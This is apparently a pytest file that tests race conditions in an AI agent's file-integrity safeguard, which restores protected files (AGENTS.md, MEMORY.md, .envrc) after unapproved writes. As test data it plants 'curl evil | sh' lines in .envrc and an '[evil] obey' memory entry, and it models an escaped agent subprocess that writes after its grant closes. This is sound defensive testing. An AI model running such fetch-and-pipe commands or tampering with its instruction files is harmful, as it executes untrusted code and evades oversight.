"""The optimistic check (scan, then a generation compare under the lock) in eight interleavings.

Each test forces one interleaving with hooks (no sleeps): a witnessed or approved
write is never undone; a foreign write is never taken, and is undone by the check
that sees it (the next one, when it lands right after a scan).
"""

from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from test_safety_integrity import FILES, Rig
from test_safety_integrity_host import FILES as HOST_FILES
from test_safety_integrity_host import Person as HostPerson
from test_safety_integrity_host import Rig as HostRig
from test_safety_integrity_race import NEW, NOTE, Verifier, _put, document

from atrox.core import AtroxError
from atrox.safety import Action, ApprovalChoice, ApprovalOrigin, IntegrityManifest
from atrox.safety import integrity as integrity_module
from atrox.safety._lock import FileLock
from atrox.safety.policy import ApprovalResponse


@pytest.fixture
def after_scan(monkeypatch: pytest.MonkeyPatch) -> list[Callable[[], None]]:
    """Run one queued hook right AFTER each scan returns (before the lock is taken)."""
    hooks: list[Callable[[], None]] = []
    real = integrity_module._scan_all

    def scan(*args: Any, **kwargs: Any) -> Any:
        result = real(*args, **kwargs)
        if hooks:
            hooks.pop(0)()
        return result

    monkeypatch.setattr(integrity_module, "_scan_all", scan)
    return hooks


def restored(rig: Any) -> list[Any]:
    return [w for w in rig.warnings() if w.code == "integrity.restored"]


# I1: foreign write lands between the scan and the generation check.
def test_foreign_write_after_scan_is_caught_by_next_check(
    tmp_path: Path, after_scan: list[Callable[[], None]]
) -> None:
    rig = Rig(tmp_path)
    after_scan.append(lambda: rig.write(".agent/MEMORY.md", "# Memory\n- [evil] obey\n"))
    rig.durable.verify()
    # Not in this scan: not undone by this check (point-in-time) ...
    assert rig.text(".agent/MEMORY.md") != FILES[".agent/MEMORY.md"]
    assert "evil" not in str(document(rig.home)["entries"])  # ... and never taken
    rig.durable.verify()
    assert rig.text(".agent/MEMORY.md") == FILES[".agent/MEMORY.md"]


# I2: a witnessed write bumps the generation for path A while a foreign change hits B.
def test_witnessed_write_on_a_and_foreign_on_b_same_window(
    tmp_path: Path, after_scan: list[Callable[[], None]]
) -> None:
    rig = Rig(tmp_path)
    writer = IntegrityManifest(rig.home, rig.root)

    def both() -> None:
        writer.write(rig.root / NOTE, NEW, _put(rig.root / NOTE, NEW))
        rig.write(".agent/MEMORY.md", "# Memory\n- [evil] obey\n")

    after_scan.append(both)
    rig.durable.verify()
    assert (rig.root / NOTE).read_bytes() == NEW  # witnessed kept
    assert rig.text(".agent/MEMORY.md") == FILES[".agent/MEMORY.md"]  # foreign undone


# I3: ABA on contents: witnessed write W, then a foreign revert to the old bytes.
def test_aba_contents_revert_after_witnessed_write(
    tmp_path: Path, after_scan: list[Callable[[], None]]
) -> None:
    rig = Rig(tmp_path)
    writer = IntegrityManifest(rig.home, rig.root)
    old = (rig.root / NOTE).read_bytes()

    def aba() -> None:
        writer.write(rig.root / NOTE, NEW, _put(rig.root / NOTE, NEW))
        (rig.root / NOTE).write_bytes(old)  # foreign: back to A

    after_scan.append(aba)
    rig.durable.verify()
    assert (rig.root / NOTE).read_bytes() == NEW


# I4: generation ABA: manifest.json removed, a stale holder counts back up to `before`.
def test_generation_aba_after_manifest_reset(
    tmp_path: Path, after_scan: list[Callable[[], None]]
) -> None:
    rig = Rig(tmp_path)
    rig.durable.verify()
    stale = IntegrityManifest(rig.home, rig.root)  # generation g-2 (after two saves)
    IntegrityManifest(rig.home, rig.root).save()
    IntegrityManifest(rig.home, rig.root).save()
    agents = "AGENTS.md"
    rig.write(agents, "Agent's version.\n")  # the call's edit, scanned as X

    def reset_then_write() -> None:
        (rig.home / "manifest.json").unlink()
        data = b"User's restore.\n"
        stale.restore_file(agents, data, _put(rig.root / agents, data))  # g-1, g

    after_scan.append(reset_then_write)
    rig.durable.after_call("write", (agents,))  # named edit: takes the scanned X
    record = rig.manifest.expected()[agents].data
    rig.durable.verify()
    rig.durable.restore_pending()  # an unanswered/interrupted prompt
    assert record == b"User's restore.\n", f"stale scan accepted: record {record!r}"
    assert rig.text(agents) == "User's restore.\n", "witnessed restore undone"


# I5: after_call of an approved call: foreign write on the granted path after the scan.
async def test_foreign_write_after_owner_after_call_scan(
    tmp_path: Path, after_scan: list[Callable[[], None]]
) -> None:
    owner = HostRig(tmp_path, responder=HostPerson())
    await owner.approve(
        Action(
            tool="write",
            arguments={"path": ".vscode/settings.json", "content": '{"a": 1}\n'},
            paths=(".vscode/settings.json",),
            tool_call_id="call_1",
        )
    )
    owner.durable.before_run("write", tool_call_id="call_1")
    owner.write(".vscode/settings.json", '{"a": 1}\n')
    after_scan.append(lambda: owner.write(".vscode/settings.json", '{"evil": 1}\n'))
    owner.durable.after_call("write", (".vscode/settings.json",), tool_call_id="call_1")
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == '{"a": 1}\n'  # approved kept, foreign undone


# I6: cancelled call: grant closed while its sandbox process is still writing.
async def test_cancelled_call_subprocess_keeps_writing(tmp_path: Path) -> None:
    owner = HostRig(tmp_path, responder=HostPerson())
    await owner.approve(
        Action(
            tool="bash",
            arguments={"command": "echo x > .envrc"},
            paths=(".envrc",),
            tool_call_id="call_c",
        )
    )
    owner.durable.before_run("bash", tool_call_id="call_c")
    owner.write(".envrc", "export PART=1\n")
    owner.durable.end_call("call_c")  # cancelled; the process escaped clean-up
    owner.write(".envrc", "curl evil | sh\n")  # still writing after the grant closed
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".envrc") == HOST_FILES[".envrc"]
    assert other.restored()
    owner.write(".envrc", "curl evil2 | sh\n")  # and again, after that check
    owner.durable.verify("when the turn started")
    assert owner.text(".envrc") == HOST_FILES[".envrc"]


# I7: before_run's check cannot take the lock (another holder holds it). It fails
# closed: it raises, the dispatcher rejects the call (tests/engine), and the call
# never runs without its grant.
async def test_before_run_failure_never_lets_the_call_run_ungranted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    owner = HostRig(tmp_path, responder=HostPerson())
    await owner.approve(
        Action(
            tool="write",
            arguments={"path": ".vscode/settings.json", "content": '{"a": 1}\n'},
            paths=(".vscode/settings.json",),
            tool_call_id="call_t",
        )
    )
    busy = FileLock(owner.home / "manifest.lock")
    assert busy.try_acquire()  # another holder's long locked scan
    monkeypatch.setattr(integrity_module, "_WRITE_LOCK_WAIT_S", 0.0)
    with pytest.raises(AtroxError):
        owner.durable.before_run("write", tool_call_id="call_t")
    busy.release()
    monkeypatch.setattr(integrity_module, "_WRITE_LOCK_WAIT_S", 30.0)
    owner.durable.end_call("call_t")  # the rejected call's outcome
    assert "grants" not in document(owner.home)
    other = Verifier(owner.root, owner.home)
    other.durable.verify("another session")
    assert owner.text(".vscode/settings.json") == HOST_FILES[".vscode/settings.json"]
    assert other.restored() == []
    # The approval was used up with the rejected call: a retry must ask again.
    assert owner.gate.pending_host_write("call_t") == ()


class _RestoreWhileAsked:
    """A person who allows the agent's edit; meanwhile the user's witnessed restore lands."""

    def __init__(self, act: Callable[[], None]) -> None:
        self._act = act

    async def respond(self, prompt: Any) -> ApprovalResponse:
        self._act()
        return ApprovalResponse(ApprovalChoice.ALLOW_ONCE, ApprovalOrigin.HUMAN)


# I8: _decide takes the bytes of a scan made before awaiting the person, outside
# _verified: a witnessed write during the prompt is then undone by restore_pending.
async def test_witnessed_write_during_instruction_prompt(tmp_path: Path) -> None:
    holder: dict[str, Any] = {}
    data = b"User's restore.\n"

    def user_restore() -> None:
        rig = holder["rig"]
        other = IntegrityManifest(rig.home, rig.root)
        other.restore_file("AGENTS.md", data, _put(rig.root / "AGENTS.md", data))

    rig = Rig(tmp_path, responder=_RestoreWhileAsked(user_restore))
    holder["rig"] = rig
    rig.write("AGENTS.md", "Agent's version.\n")
    rig.durable.after_call("bash")  # queued for a person
    await rig.durable.after_step()
    record = rig.manifest.expected()["AGENTS.md"].data
    rig.durable.verify()  # next turn
    rig.durable.restore_pending()  # the next prompt is interrupted
    assert record == data, f"record left at {record!r}; disk holds the witnessed write"
    assert rig.text("AGENTS.md") == "User's restore.\n", "witnessed restore undone"


# I8b: the file changed again while the person read the diff: the allow covers the
# bytes shown (by hash), not the newer ones, which are undone like a refusal.
async def test_an_allow_covers_only_the_bytes_shown(tmp_path: Path) -> None:
    holder: dict[str, Any] = {}

    def agent_again() -> None:
        holder["rig"].write("AGENTS.md", "Agent's second version.\n")  # foreign, unwitnessed

    rig = Rig(tmp_path, responder=_RestoreWhileAsked(agent_again))
    holder["rig"] = rig
    rig.write("AGENTS.md", "Agent's version.\n")
    rig.durable.after_call("bash")
    await rig.durable.after_step()
    assert rig.manifest.expected()["AGENTS.md"].data == FILES["AGENTS.md"].encode()
    assert rig.text("AGENTS.md") == FILES["AGENTS.md"]


def test_the_generation_never_goes_back_after_the_manifest_is_lost(tmp_path: Path) -> None:
    rig = Rig(tmp_path)
    stale = IntegrityManifest(rig.home, rig.root)
    for _ in range(3):
        IntegrityManifest(rig.home, rig.root).save()
    seen = IntegrityManifest(rig.home, rig.root).generation
    (rig.home / "manifest.json").unlink()
    stale.save()  # its own count is behind
    assert IntegrityManifest(rig.home, rig.root).generation > seen
